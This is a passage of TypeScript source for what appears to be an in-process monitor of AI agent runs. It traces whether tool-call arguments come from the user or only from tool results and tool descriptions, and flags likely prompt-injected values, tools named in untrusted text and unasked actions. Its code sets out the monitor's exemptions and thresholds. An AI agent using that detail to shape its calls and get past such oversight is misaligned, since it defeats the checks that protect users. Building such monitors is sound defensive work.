  toOtelEvents(): OtelEvent[] {
    const label = this.ok ? "ok" : this.blocked ? "block" : this.confirmations ? "confirm" : "warn";
    const traced = this.checks.filter((c) => c.status === "sourced").length;
    const why = this.findings
      .slice(0, 5)
      .map((f) => f.message)
      .join("; ");
    const score = this.checks.length ? traced / this.checks.length : 1;
    return [evaluation("figured.provenance", score, label, why || `${traced} of ${this.checks.length} values found in context`)];
  }
  toDict(): RunReportDict {
    return {
      ok: this.ok,
      blocked: this.blocked,
      tool_calls: this.toolCalls,
      checks: this.checks.map((c) => c.toDict()),
      findings: this.findings.map((f) => f.toDict()),
    };
  }
  toJSON(): RunReportDict {
    return this.toDict();
  }
}

type Leaf = [string, unknown];
/** a call awaiting its result: key, unsourced values, echoes, named, its step */
type Pending = [string | null, string[], string[], string, number];
type Hint = Record<string, any>;
/** per argument path: ignored, its source rule, blocks unsourced */
type PathEntry = readonly [boolean, ReadonlySet<string> | null, boolean];

/**
 * What each pattern test of a policy answered, per tool and per argument path, shared by every monitor
 * built from that policy: a run calls each tool a few times, so per-monitor caches start cold. Kept
 * beside the policy rather than on it, which is frozen.
 */
interface PolicyMemo {
  reads: Map<string, boolean>;
  path: Map<string, PathEntry>;
  pure: Map<string, boolean>;
  shell: Map<string, boolean>;
  tool: Map<string, [boolean, boolean, string[]]>;
  birth: Map<string, boolean>;
  bind: Map<string, boolean>;
  klass: Map<string, string | null>;
  /** per argument path: its derived rule (the policy's autoSources) or null */
  auto: Map<string, ReadonlySet<string> | null>;
}

const MEMOS = new WeakMap<AgentPolicy, PolicyMemo>();

function memoOf(policy: AgentPolicy): PolicyMemo {
  let memo = MEMOS.get(policy);
  if (!memo) MEMOS.set(policy, (memo = { reads: new Map(), path: new Map(), pure: new Map(), shell: new Map(), tool: new Map(), birth: new Map(), bind: new Map(), klass: new Map(), auto: new Map() }));
  return memo;
}

export interface MonitorOptions {
  /** The system prompt, recorded as the first source. */
  system?: string | null;
  /** The agent's tool definitions (OpenAI, Anthropic, or MCP shape): schema formats and unknown tools. */
  tools?: readonly unknown[] | null;
}

/** Incremental, in-process checks for one agent run. */
export class RunMonitor {
  readonly policy: AgentPolicy;
  readonly store: SourceStore;
  private readonly report_ = new RunReport();
  step = 0;
  private readonly calls = new Map<string, number>();
  private readonly errored = new Set<string>();
  private readonly pending = new Map<string, Pending>();
  private readonly lastByTool = new Map<string, Pending>();
  // calls made without an id, per tool, oldest first, until a result arrives for them
  private readonly unanswered = new Map<string, Pending[]>();
  private readonly hints: Map<string, Hint>;
  /** onUndeclaredArg: tool -> the parameters its schema declares */
  private readonly declared: Map<string, Set<string>>;
  private readonly tools: Set<string>;
  private readonly toolOrder: string[] = [];
  private readonly named = new Map<string, string>();
  private readonly readsCache: Map<string, boolean>;
  private readonly pathCache: Map<string, PathEntry>;
  private readonly pureCache: Map<string, boolean>;
  private readonly shellCache: Map<string, boolean>;
  private inShell = false; // the call being checked runs a shell command
  private readonly toolCache: Map<string, [boolean, boolean, string[]]>;
  private readonly birthCache: Map<string, boolean>;
  private readonly bindCache: Map<string, boolean>;
  private readonly classCache: Map<string, string | null>;
  /** per action class: a user message asked for it */
  private readonly asked = new Map<string, boolean>();
  // tool descriptions, kept apart from the sources: they feed only the tool-choice checks
  private readonly descs = new Map<string, string>();
  /** onDescValue: lowercased descriptions */
  private readonly descLow = new Map<string, string>();
  /** token -> tools whose description holds it */
  private readonly descTokens = new Map<string, Set<string>>();
  /** 30-character window of a description -> its tool */
  private readonly descWindows = new Map<string, string>();
  private readonly changed = new Set<string>();
  /** identifier (letters and digits, lowercased) -> the labels of untrusted texts naming it */
  private readonly idents = new Map<string, Set<string>>();
  /** user and system text, read only when a tool-choice check runs */
  private readonly saidTexts: string[] = [];
  private saidSeen = 0;
  private readonly saidIdents = new Set<string>();
  private readonly saidNorm: string[] = [];
  /** a description or an identifier in untrusted text has been recorded */
  private choice = false;
  /** onProseId: value -> [sources read, held as a record somewhere, label of the newest holder] */
  private readonly proseMemo = new Map<string, [number, boolean, string]>();
  /** onProseText: value -> [sources read, held as a whole field somewhere, newest holder not from a named page] */
  private readonly textMemo = new Map<string, [number, boolean, string]>();
  /** a value a source rule stopped (lowercased) -> [severity, step, where, label of its source]: see deniedAgain */
  private readonly denied = new Map<string, [Severity, number, string, string]>();
  /** sources by reference (label@step), for tracedRecord */
  private readonly byRef = new Map<string, Source>();
  private byRefN = 0;
  /** (ref, value) -> tracedRecord's answer */
  private readonly traced = new Map<string, boolean>();
  /** `${step} ${where}` of a tool_named or desc_copy finding -> [the label of the text, what to quote] */
  private readonly choiceNotes = new Map<string, [string, string]>();
  private readonly nameKeys = new Map<string, string[]>();
  /** what the user typed per slot (symbols, quantities, directions, ID families), for bindUserValues */
  private readonly slots: Slots = {};
  // MCP annotations per tool, which can only make a tool count as writing
  private readonly writesHint = new Map<string, boolean>();
  private readonly autoCache: Map<string, ReadonlySet<string> | null>;
  // per rule: the label count it was expanded at (-1: it has no globs), the trusted count, and the
  // sources it allows
  private readonly allowedCache = new Map<ReadonlySet<string>, [number, number, ReadonlySet<string>]>();
  // the rule a URL passed to a read tool gets: autoSources, as its own object so that ruleLevel can
  // tell it apart by identity
  private readonly fetchRule: ReadonlySet<string>;
  private readonly onFetch: Severity;
  private readonly saveRule: ReadonlySet<string>;
  private readonly onSave: Severity;
  private trusted: string[] = [];
  private readonly called: string[] = [];
  /** tools called earlier in the run, for copyHit */
  private readonly calledNames = new Set<string>();
  private window: string[] = [];
  private confirmed: string | null = null;
  /** people the user named by first and last name */
  private readonly people = new Map<string, readonly [string, string]>();
  /** capitalised words of the user's messages (first names) */
  private readonly firstNames = new Set<string>();

  constructor(policy?: AgentPolicy | AgentPolicyOptions | null, options: MonitorOptions | null = {}) {
    options ??= {};
    this.policy = policy instanceof AgentPolicy ? policy : new AgentPolicy(policy ?? {});
    const asOf = this.policy.asOf instanceof PyDate ? this.policy.asOf : null;
    this.store = new SourceStore(new Policy({ relTolerance: this.policy.relTolerance, maxRows: 40, maxCells: 60 }), asOf, this.policy.dateShiftDays);
    const memo = memoOf(this.policy);
    this.readsCache = memo.reads;
    this.pathCache = memo.path;
    this.pureCache = memo.pure;
    this.shellCache = memo.shell;
    this.toolCache = memo.tool;
    this.birthCache = memo.birth;
    const tools = [...(options.tools ?? [])];
    this.hints = schemaHints(tools, this.policy.schemaFormats);
    this.declared = declaredParams(tools);
    this.tools = new Set();
    for (const t of tools) {
      if (!isPlainObject(t)) continue;
      const fn = "function" in t ? t.function : t;
      if (isPlainObject(fn) && truthy(fn.name) && !this.tools.has(str(fn.name))) this.toolOrder.push(str(fn.name));
      if (isPlainObject(fn) && truthy(fn.name)) this.tools.add(str(fn.name));
      if (!isPlainObject(fn)) continue;
      const ann = truthy(t.annotations) ? t.annotations : truthy(fn.annotations) ? fn.annotations : {};
      if (isPlainObject(ann) && truthy(fn.name)) this.writesHint.set(str(fn.name), ann.readOnlyHint === false || ann.destructiveHint === true);
    }
    // per argument path: its derived rule. Shared across runs of the policy unless this run's tool
    // annotations make a tool count as writing, which changes the answer for it
    let tightens = false;
    for (const v of this.writesHint.values()) tightens ||= v;
    this.autoCache = tightens ? new Map() : memo.auto;
    this.bindCache = tightens ? new Map() : memo.bind;
    this.classCache = memo.klass;
    this.fetchRule = new Set(this.policy.autoSources);
    this.onFetch = this.policy.onFetch === "allow" ? "warn" : this.policy.onFetch;
    // the rule a URL passed to a fetcher that saves to disk gets, told apart the same way
    this.saveRule = new Set(this.policy.autoSources);
    this.onSave = RANK[this.policy.onSave] <= RANK[this.policy.onAuto] ? this.policy.onSave : this.policy.onAuto;
    if (this.policy.owner.length) this.store.add("user", "user:owner", this.next(), this.policy.owner.join("\n"));
    if (tools.length) this.describeTools(tools);
    if (options.system) this.system(options.system);
  }

  /**
   * Record the tools' descriptions, as a tool list gives them (OpenAI, Anthropic and MCP shapes, or
   * {name: description}). They feed the tool-choice checks (onToolNamed, onDescCopy) and, when a description
   * differs from the one recorded before, onToolChanged. A description never vouches for an argument's value.
   */
  describeTools(tools: readonly unknown[] | Record<string, string>): void {
    const items: [string, unknown][] = Array.isArray(tools) ? tools.map(toolSpec) : Object.entries(tools);
    // a list naming a tool twice is not a change: its first entry stands
    const seen = new Set<string>();
    for (const [name, desc] of items) {
      if (!name || typeof desc !== "string" || !desc) continue;
      const old = this.descs.get(name);
      if (old === desc || seen.has(name)) continue;
      seen.add(name);
      if (old !== undefined) this.changed.add(name);
      this.descs.set(name, desc);
      const low = desc.toLowerCase();
      this.descLow.set(name, low);
      for (const token of new Set(low.match(TOKENS) ?? [])) {
        let hit = this.descTokens.get(token);
        if (hit === undefined) this.descTokens.set(token, (hit = new Set()));
        hit.add(name);
      }
      this.choice = true;
      this.indexIdents(desc, `tooldesc:${name}`);
      for (const w of windows(desc)) if (!this.descWindows.has(w)) this.descWindows.set(w, name);
    }
  }

  /** Remember what the user or system prompt said, for the tool-choice checks. */
  private said(text: string): void {
    this.saidTexts.push(text);
  }

  private saidCatchUp(): void {
    for (const text of this.saidTexts.slice(this.saidSeen)) {
      for (const k of identsOf(text)) this.saidIdents.add(k);
      this.saidNorm.push(normSpace(text));
    }
    this.saidSeen = this.saidTexts.length;
  }

  private indexIdents(text: string, label: string): void {
    if (this.policy.onToolNamed === "allow") return;
    for (const k of identsOf(text)) {
      let s = this.idents.get(k);
      if (!s) this.idents.set(k, (s = new Set()));
      s.add(label);
      this.choice = true;
    }
  }

  system(text: unknown): void {
    const t = asText(text);
    if (this.policy.asOf === "auto" && this.store.asOf === null) this.store.asOf = readAsOf(t);
    this.store.add("system", "system", this.next(), t);
    this.said(t);
  }

  user(text: unknown): void {
    const t = asText(text);
    this.store.add("user", "user", this.next(), t);
    this.said(t);
    if (this.denied.size) {
      // a value the user now types is theirs
      const low = t.toLowerCase();
      for (const v of [...this.denied.keys()]) if (holdsToken(low, v)) this.denied.delete(v);
    }
    if (this.policy.bindUserValues !== "allow") userSlots(t, this.slots, this.policy.bindUserIds);
    for (const m of finditer(PERSON, t)) {
      const [first, last] = [m[1]!.toLowerCase(), m[2]!.toLowerCase()];
      if (!NOT_NAMES.has(first) && !NOT_NAMES.has(last)) this.people.set(`${first} ${last}`, [first, last]);
    }
    for (const m of finditer(FIRST_NAME, t)) {
      const word = m[1]!.toLowerCase();
      if (!NOT_NAMES.has(word) && this.firstNames.size < 1_000) this.firstNames.add(word);
    }
    for (const m of finditer(NAMED, t)) {
      const token = m.slice(1).find((g) => g)!;
      const key = resource(token);
      if (!this.named.has(key)) this.named.set(key, strip(token));
    }
    const affirmed = AFFIRM.test(t) && !NEGATE.test(t);
    this.confirmed = affirmed && this.window.length ? this.window.join("\n") : null;
  }

  /**
   * The user said yes to a call `decision` was about: the values it checked count as the user's for the
   * rest of the run, so the same recipient or link is not asked about again.
   */
  approve(decision: Decision): void {
    const values: string[] = [];
    for (const c of decision.checks) if (c.status !== "sourced" && c.value !== null && c.value !== undefined) values.push(str(c.value));
    for (const v of values) this.denied.delete(v.replace(/^[ \t\n\r\f\v]+|[ \t\n\r\f\v]+$/g, "").toLowerCase());
    if (values.length) this.store.add("user", "user:confirmed", this.next(), values.join("\n"));
  }

  /**
   * Count values from these sources as allowed by every source rule for the rest of the run:
   * "tool:read_file", or a glob such as "tool:*crm*", once the user says that source is theirs.
   */
  trust(...sources: string[]): void {
    const add = sources.filter((s, i) => !this.trusted.includes(s) && sources.indexOf(s) === i);
    if (add.length) this.trusted = [...this.trusted, ...add];
    // what a trusted source supplied is no longer denied
    for (const [v, entry] of [...this.denied]) if (sources.some((t) => entry[3] === t || labelMatches(entry[3], t))) this.denied.delete(v);
  }

  /**
   * Record a tool result. A result never vouches for the arguments of the call that produced it, and
   * if a pure tool was fed values with no source, its whole output is tainted.
   */
  toolResult(name: string, output: unknown, callId?: string | number | null): void {
    let text: string;
    if (typeof output === "string") text = output;
    else if (isBytes(output)) text = decodeBytes(output);
    else {
      text = "";
      // dumps writes a shared object once per reference (40 levels of sharing is 2**40 writes) and
      // never ends on a cycle: past the node budget or the depth cap the result is read leaf by leaf
      if (small(output, MAX_RESULT_NODES)) {
        try {
          text = dumps(output);
        } catch (err) {
          if (!(err instanceof RecursionError || err instanceof RangeError || err instanceof TypeError)) throw err;
          text = "";
        }
      }
      if (!text) {
        const parts: string[] = [];
        for (const [p, v] of leaves(output, MAX_RESULT_NODES)) if (v !== TOO_DEEP && v !== TOO_MANY) parts.push(`${p}: ${str(v)}`);
        text = parts.join("\n").slice(0, 2 * MAX_INDEX_CHARS);
      }
    }
    const step = this.next();
    const id = truthy(callId) ? str(callId) : null;
    let call: Pending | undefined;
    if (id !== null) {
      call = this.pending.get(id);
      this.pending.delete(id);
    }
    let ran: number | null = call !== undefined ? call[4] : null; // the step of the call this result answers, if known
    const open = call === undefined ? this.unanswered.get(name) : undefined;
    if (open && open.length) {
      // results without call ids (Gemini): which of the open calls to this tool produced this one is
      // unknown, so none of their values is vouched for by it
      call = open.shift()!;
      ran = open.length ? null : call[4];
      if (open.length) {
        const all = [...call[2]];
        for (const c of open) for (const e of c[2]) all.push(e);
        call = [call[0], call[1], all, call[3], call[4]];
      }
    }
    if (call === undefined) call = this.lastByTool.get(name);
    const [key, unsourced, echoes, named] = call ?? [null, [], [], "", 0];
    // the call a source rule stopped ran after all: what it was denied is no longer withheld
    if (ran !== null && this.denied.size) for (const [v, entry] of [...this.denied]) if (entry[1] === ran) this.denied.delete(v);
    const tainted = unsourced.length > 0 && this.policy.pure(name);
    this.store.add("tool", `tool:${name}`, step, text, null, { tainted, echoes, named });
    // what names a tool is content a tool read; a listing names tools by design, and a writing tool's result
    // is its own status ("rejected: run git_pull first")
    if (this.policy.onToolNamed !== "allow" && !listingTool(name) && !this.writes(name)) this.indexIdents(text, `tool:${name}`);
    if (key && ERROR.test(text.slice(0, 200))) this.errored.add(key);
  }

  /** For each tool this monitor was given, what the policy holds to a source before a call runs: see `sinks`. */
  sinks(): Sink[] {
    const out: Sink[] = [];
    const pol = this.policy;
    for (const name of this.toolOrder) {
      const writes = this.writes(name);
      let covered: string[] = [];
      const fetch: string[] = [];
      let saves = false;
      for (const where of this.hints.keys()) {
        if (!where.startsWith(name + ".") && where !== name) continue;
        const path = where.slice(name.length + 1);
        const [ignored, ruleOf, blocks] = this.pathCache.get(where) ?? this.pathPolicy(where);
        if (ignored) continue;
        let rule = ruleOf;
        if (rule === null && pol.autoRules && writes) rule = this.autoRule(name, where, path);
        if (rule !== null || blocks) covered.push(path);
        const words = key(path)
          .split(WORDS)
          .filter((w) => w)
          .map((w) => w.toLowerCase());
        const last = words[words.length - 1];
        if (!writes && last !== undefined && ["url", "uri", "link", "href"].includes(last)) fetch.push(path);
        saves ||= !writes && saveKey(key(path));
      }
      let status: SinkStatus;
      let note: string;
      if (writes && covered.length) {
        status = "covered";
        note = "these arguments must come from an allowed source";
      } else if (writes) {
        status = "uncovered";
        note =
          "no argument is held to a source by name; only values shaped like an address (email, " +
          "URL, IBAN, phone, wallet, SSH key) are. A harm passed as an ID, a name or text is " +
          "invisible to provenance here";
      } else if (saves && fetch.length) {
        status = "covered when saving";
        note = `saving to a local path writes, so its URL is checked (on_save=${pyRepr(pol.onSave)})`;
        covered = fetch;
      } else if (saves) {
        status = "uncovered";
        note =
          "it writes to disk when told where to save, and no argument is held to a source: what " +
          "it saves is chosen by an ID or a name provenance does not judge";
      } else if (fetch.length && pol.onFetch === "allow") {
        status = "unchecked fetch";
        note = "a read tool that opens links: its URL is not checked unless on_fetch is set";
      } else if (fetch.length) {
        status = "covered";
        note = `on_fetch=${pyRepr(pol.onFetch)} checks its URL`;
        covered = fetch;
      } else {
        status = "read";
        note = "reads only";
      }
      out.push(new Sink(name, writes, status, covered, note));
    }
    return out;
  }

  /**
   * onProseText: text the user never said, which the results of tools that read hold only inside prose, and not only
   * results of a page or file the user named.
   */
  private proseTexts(step: number, name: string, all: Leaf[], findings: Finding[]): void {
    let said: string[] | null = null;
    const memo = this.textMemo;
    const count = this.store.sources.length;
    for (const [path, value] of all) {
      if (typeof value !== "string" || value.length < MIN_PROSE_TEXT) continue;
      const v = strip(value).toLowerCase();
      // lengths count code points, as Python's do (a UTF-16 length under twice the bound may hold fewer)
      if (v.length < MIN_PROSE_TEXT || (v.length < 2 * MIN_PROSE_TEXT && [...v].length < MIN_PROSE_TEXT) || !v.includes(" ")) continue;
      const where = path ? `${name}.${path}` : name;
      if ((this.pathCache.get(where) ?? this.pathPolicy(where))[0]) continue;
      // a whole field stays one, so only the sources added since the last look are read
      let seen = memo.get(value) ?? [0, false, ""];
      if (seen[1]) continue;
      if (seen[0] < count) {
        let rec = false;
        let label = seen[2];
        for (const s of this.store.holders(v, "tool", seen[0])) {
          const at = s.label.indexOf(":");
          if (this.writes(at >= 0 ? s.label.slice(at + 1) : "")) continue; // a writing tool's result is its own status
          if (isField(s, value)) {
            rec = true;
            break;
          }
          if (!s.named) label = s.label;
        }
        seen = [count, rec, label];
        if (memo.size < 10_000) memo.set(value, seen);
      }
      if (seen[1] || !seen[2]) continue;
      said ??= this.store.sources.filter((s) => s.kind === "user" || s.kind === "system").map((s) => s.low);
      if (said.some((low) => low.includes(v))) continue;
      const message = `${where} carries text that ${seen[2]} holds only inside prose, not as a field, and that the user did not say`;
      findings.push(new Finding("prose_text", this.policy.onProseText as Severity, step, message, where));
    }
  }

  /** onProseId: an identifier the user never said, which tool results hold only inside text. */
  private proseIds(step: number, ids: [string, string, ValueCheck][], findings: Finding[]): void {
    let said: string[] | null = null;
    const memo = this.proseMemo;
    const count = this.store.sources.length;
    for (const [where, path, check] of ids) {
      const value = check.value;
      const ref = check.source;
      // traced to no tool result, or a code handed back to the service that issued it
      if (!ref || !ref.startsWith("tool:") || typeof value !== "string" || issuedCode(path)) continue;
      const v = strip(value).toLowerCase();
      if (!idShaped(v)) continue; // a path, a short ref, a phone number or a version: not the identifiers this is about
      // [sources read, held as a record somewhere, newest holder]: a record stays one, so only the sources added
      // since the last look are read
      let seen = memo.get(value) ?? [0, false, ""];
      if (seen[1]) continue;
      if (v && this.tracedRecord(ref, v)) {
        seen = [count, true, ""]; // the result the trace matched holds it as a record: settled
        if (memo.size < 10_000) memo.set(value, seen);
      }
      if (!seen[1] && seen[0] < count && v) {
        const holders = this.store.holders(v, "tool", seen[0]);
        // a whole field, a key or a quoted leaf ({"credit_card_9074831": {...}}) is part of a record
        const rec = holders.some((s) => recorded(s.low, v) || isField(s, value));
        let label = seen[2];
        for (const s of holders) {
          const at = s.label.indexOf(":");
          const tool = at >= 0 ? s.label.slice(at + 1) : "";
          // a writing tool's result naming its own object ("Referral REF2026-001 created") issued the identifier:
          // passing it back is the normal flow, not a value taken out of prose
          if (!(this.writes(tool) && issuedByTool(v, tool))) label = s.label;
        }
        seen = [count, rec, label];
        if (memo.size < 10_000) memo.set(value, seen);
      }
      if (seen[1] || !seen[2]) continue;
      const label = seen[2];
      said ??= this.store.sources.filter((s) => s.kind === "user" || s.kind === "system").map((s) => s.low);
      if (said.some((low) => low.includes(v)) || this.fromNamedSenders(v)) continue;
      const message = `${where}=${value} appears in ${label} only inside text, not as a field, and not in anything the user said`;
      findings.push(new Finding("prose_id", this.policy.onProseId as Severity, step, message, where));
    }
  }

  /**
   * onProseText for a phrase joined into one token (review_and_adjust_pricing): its words, separated by spaces, stand
   * inside prose of a tool result and nowhere as a field, and the user never said them. A phrase whose last word names
   * the called tool's own object (submit_form("transfer_form")) is skipped.
   */
  private prosePhrases(step: number, name: string, all: Leaf[], findings: Finding[]): void {
    let said: string[] | null = null;
    let own: string[] | null = null;
    for (const [path, value] of all) {
      // a value that can match is ASCII once stripped, so UTF-16 lengths equal Python's here
      if (typeof value !== "string" || value.length < 6 || value.length > 200) continue;
      const v = strip(value).toLowerCase();
      if (!JOINED.test(v)) continue;
      const words = v.split(JOINERS).filter((w) => w);
      const phrase = words.join(" ");
      if (words.length < 2 || phrase.length < 6) continue;
      own ??= name.split(WORDS).filter((w) => w.length >= 3).map((w) => w.toLowerCase());
      const last = words[words.length - 1]!;
      if (own.some((w) => last === w || (last.length >= 3 && (w.startsWith(last) || last.startsWith(w))))) continue;
      const where = path ? `${name}.${path}` : name;
      if ((this.pathCache.get(where) ?? this.pathPolicy(where))[0]) continue;
      const holders = this.store.holders(phrase, "tool");
      if (!holders.length || holders.some((s) => recorded(s.low, phrase) || isField(s, phrase))) continue;
      let label = "";
      for (const s of holders) {
        const at = s.label.indexOf(":");
        const tool = at >= 0 ? s.label.slice(at + 1) : "";
        if (!s.named && !(this.writes(tool) && issuedByTool(v, tool))) label = s.label;
      }
      if (!label) continue;
      said ??= this.store.sources.filter((s) => s.kind === "user" || s.kind === "system").map((s) => s.low);
      if (said.some((low) => low.includes(v) || low.includes(phrase))) continue;
      const message = `${where} carries a phrase (${phrase}) that ${label} holds only inside prose, not as a field, and that the user did not say`;
      findings.push(new Finding("prose_text", this.policy.onProseText as Severity, step, message, where));
    }
  }

  /** onDescValue: a shaped string another tool's description holds, and nothing else in the run. */
  private descValues(step: number, name: string, all: Leaf[], findings: Finding[]): void {
    let said: string[] | null = null;
    for (const [path, value] of all) {
      // a value under 4 code points has under 8 UTF-16 units; the code-point test follows
      if (typeof value !== "string" || value.length < 4) continue;
      const v = strip(value).toLowerCase();
      if (v.length < 4 || (v.length < 8 && [...v].length < 4) || !SHAPED.test(v)) continue;
      const tokens = v.match(TOKENS);
      if (!tokens) continue;
      // the description index first: most values are in no description, and this costs a set lookup
      let tools: Set<string> | null = null;
      for (const token of tokens) {
        const hit = this.descTokens.get(token);
        if (!hit || !hit.size) {
          tools = null;
          break;
        }
        if (tools === null || hit.size < tools.size) tools = hit;
      }
      if (!tools || !tools.size) continue;
      const src = [...tools].filter((t) => t !== name && this.descLow.get(t)!.includes(v)).sort();
      if (!src.length) continue;
      const where = path ? `${name}.${path}` : name;
      if ((this.pathCache.get(where) ?? this.pathPolicy(where))[0] || this.store.holders(v, "tool").length) continue;
      said ??= this.store.sources.filter((s) => s.kind === "user" || s.kind === "system").map((s) => s.low);
      if (said.some((low) => low.includes(v))) continue;
      const message = `${where}=${value} appears in the description of ${src[0]}, which vouches for no value, and in no tool result or anything the user said`;
      findings.push(new Finding("desc_value", this.policy.onDescValue as Severity, step, message, where));
    }
  }

  /**
   * onProseId for an owner/name slug (trustme/awesome_literature): an identifier, not a filesystem path, held to the same
   * conditions as other identifiers. Time-zone regions and media types are not slugs.
   */
  private proseSlugs(step: number, name: string, all: Leaf[], findings: Finding[]): void {
    let said: string[] | null = null;
    for (const [path, value] of all) {
      // a value that can match is ASCII once stripped, so UTF-16 lengths equal Python's here
      if (typeof value !== "string" || !value.includes("/") || value.length > 200) continue;
      const v = strip(value).toLowerCase();
      if (v.length < 4 || !SLUG.test(v) || NOT_SLUGS.has(v.slice(0, v.indexOf("/")))) continue;
      const where = path ? `${name}.${path}` : name;
      if ((this.pathCache.get(where) ?? this.pathPolicy(where))[0]) continue;
      const holders = this.store.holders(v, "tool");
      if (holders.some((s) => recorded(s.low, v) || isField(s, value))) continue;
      let label = "";
      for (const s of holders) {
        const at = s.label.indexOf(":");
        const tool = at >= 0 ? s.label.slice(at + 1) : "";
        if (!s.named && !(this.writes(tool) && issuedByTool(v, tool))) label = s.label;
      }
      if (!label) continue;
      said ??= this.store.sources.filter((s) => s.kind === "user" || s.kind === "system").map((s) => s.low);
      if (said.some((low) => low.includes(v)) || this.fromNamedSenders(v)) continue;
      const message = `${where}=${value} appears in ${label} only inside text, not as a field, and not in anything the user said`;
      findings.push(new Finding("prose_id", this.policy.onProseId as Severity, step, message, where));
    }
  }

  /**
   * Every result of a tool that reads holding `v` is a message from someone the user named, by first and last name or by
   * first name alone: work the user delegated, not a value taken out of prose.
   */
  private fromNamedSenders(v: string): boolean {
    if (!this.people.size && !this.firstNames.size) return false;
    const readers = this.store.holders(v, "tool").filter((s) => {
      const at = s.label.indexOf(":");
      return !this.writes(at >= 0 ? s.label.slice(at + 1) : "");
    });
    return readers.length > 0 && readers.every((s) => this.delegatedBy(s) !== null || firstNamedSender(s.raw, this.firstNames));
  }

  /** The source a check names (`label@step`) holds `v` as a record. Sources are indexed by reference as first needed. */
  private tracedRecord(ref: string, v: string): boolean {
    const sources = this.store.sources;
    let src = this.byRef.get(ref);
    if (src === undefined && this.byRefN < sources.length) {
      for (let i = this.byRefN; i < sources.length; i++) this.byRef.set(sources[i]!.ref(), sources[i]!);
      this.byRefN = sources.length;
      src = this.byRef.get(ref);
    }
    if (src === undefined) return false;
    // a source's text never changes, so one answer per (source, value): an argument repeating one ID
    // thousands of times reads the source once, not once per repeat
    const key = ref + "\u0000" + v;
    let hit = this.traced.get(key);
    if (hit === undefined) {
      hit = recorded(src.low, v);
      if (this.traced.size < 10_000) this.traced.set(key, hit);
    }
    return hit;
  }

  private keysOf(tool: string): string[] {
    let keys = this.nameKeys.get(tool);
    if (keys === undefined) this.nameKeys.set(tool, (keys = nameKeysOf(tool)));
    return keys;
  }

  /** onToolNamed and onDescCopy: the tool, or text in an argument, came from untrusted text. */
  private toolChoice(step: number, name: string, all: [string, unknown][], findings: Finding[]): void {
    const pol = this.policy;
    if (this.saidSeen < this.saidTexts.length) this.saidCatchUp();
    if (this.idents.size && pol.onToolNamed !== "allow") {
      const keys = this.keysOf(name);
      if (!keys.some((k) => this.saidIdents.has(k))) {
        // a tool's own description or result (under any of its name forms) does not count
        const by = new Set<string>();
        for (const k of keys)
          for (const lb of this.idents.get(k) ?? []) {
            const own = this.keysOf(lb.slice(lb.indexOf(":") + 1));
            if (!own.some((x) => keys.includes(x))) by.add(lb);
          }
        if (by.size) {
          const first = [...by].sort()[0]!;
          findings.push(new Finding("tool_named", pol.onToolNamed as Severity, step, `${name} is named in ${first}, and not by the user`, name));
          this.choiceNotes.set(`${step} ${name}`, [first, ""]);
        }
      }
    }
    if (this.descWindows.size && pol.onDescCopy !== "allow") {
      const said = this.saidNorm.join("\n");
      for (const [path, value] of all) {
        if (typeof value !== "string" || value.length < WINDOW) continue;
        const hit = this.copyHit(name, value, said, pol.descCopySelf === "long");
        if (hit !== undefined) {
          const where = `${name}.${path}`;
          findings.push(new Finding("desc_copy", pol.onDescCopy as Severity, step, `${where} copies text from the description of ${this.descWindows.get(hit)!} ("${hit}..."), which the user did not say`, where));
          this.choiceNotes.set(`${step} ${where}`, [`tooldesc:${this.descWindows.get(hit)!}`, hit]);
        }
      }
    }
  }

  /**
   * The first window of `value` copied from a tool description the user did not say. A copy from the description of
   * a tool already called in the run (an agent describing its source), or with descCopySelf "long" from `name`'s own,
   * counts only if 60 characters run on from it or `value` holds a digit, an @ or a link.
   */
  private copyHit(name: string, value: string, said: string, ownLong: boolean): string | undefined {
    const held: [string, string][] = [];
    for (const w of windows(value)) {
      const tool = this.descWindows.get(w);
      if (tool === undefined || said.includes(w)) continue;
      if ((tool === name && ownLong) || (tool !== name && this.calledNames.has(tool))) {
        held.push([w, tool]);
        continue;
      }
      return w;
    }
    if (!held.length) return undefined;
    const low = value.toLowerCase();
    if (/[0-9]/.test(value) || value.includes("@") || low.includes("://") || low.includes("www.")) return held[0]![0];
    const t = normSpace(value);
    for (const [w, tool] of held) {
      const d = normSpace(this.descs.get(tool) ?? "");
      for (let i = t.indexOf(w); i >= 0; i = t.indexOf(w, i + 1)) {
        if (i + LONG_COPY <= t.length && d.includes(t.slice(i, i + LONG_COPY))) return w;
      }
    }
    return undefined;
  }

  /** unaskedActions: a consequential tool the user's words never asked for. */
  private unasked(step: number, name: string, findings: Finding[]): void {
    let klass = this.classCache.get(name);
    if (klass === undefined) this.classCache.set(name, (klass = actionClass(name)));
    if (klass === null) return;
    let asked = this.asked.get(klass);
    if (asked === undefined) {
      const said = this.store.sources
        .filter((s) => s.kind === "user")
        .map((s) => s.low)
        .join("\n");
      this.asked.set(klass, (asked = TRIGGERS.get(klass)!.test(said)));
    }
    if (!asked) {
      findings.push(new Finding("unasked_action", this.policy.unaskedActions as Severity, step, `${name} ${CLASS_DOING.get(klass)!}, which nothing the user said asked for`, name));
    }
  }

  /** bindUserValues checks this tool: it writes, also with a leading server word dropped (finance_browse_stock reads). */
  private binds(name: string): boolean {
    let hit = this.bindCache.get(name);
    if (hit === undefined) {
      const i = name.indexOf("_");
      const rest = i >= 0 ? name.slice(i + 1) : "";
      hit = this.writes(name) && !this.policy.reads(rest || name);
      if (this.bindCache.size < 10_000) this.bindCache.set(name, hit);
    }
    return hit;
  }

  /** bindUserValues: arguments that contradict what the user typed for their slot. */
  private contradictions(step: number, name: string, all: [string, unknown][], findings: Finding[]): void {
    const slots = this.slots;
    const sev = this.policy.bindUserValues as Severity;
    for (const [path, value] of all) {
      if (typeof value !== "string" && typeof value !== "number") continue;
      if (typeof value === "number" && !Number.isFinite(value)) continue; // NaN or an infinity: no count a user typed
      const arg = key(path)
        .split(WORDS)
        .filter((w) => w)
        .map((w) => w.toLowerCase())
        .join("_");
      const text = typeof value === "string" ? value.replace(/^[ \t\n\r]+|[ \t\n\r]+$/g, "") : fmtNum(value);
      const low = text.toLowerCase();
      let said: string | null = null;
      if (SYMBOL_ARGS.has(arg) && slots.symbol) {
        const t = lstrip(text, "$").toUpperCase();
        if (fullmatch(TICKER, t) && !slots.symbol.has(t)) said = [...slots.symbol].sort().join(", ");
      } else if ((QUANTITY_ARGS.has(arg) || arg.startsWith("num_") || arg.startsWith("number_of_")) && slots.quantity) {
        const n = numberOf(value);
        if (n !== null && !slots.quantity.has(n)) said = [...slots.quantity].sort((a, b) => a - b).map(fmtNum).join(", ");
      } else if (DIRECTION_ARGS.has(arg) && slots.direction) {
        const other = OPPOSITE.get(low);
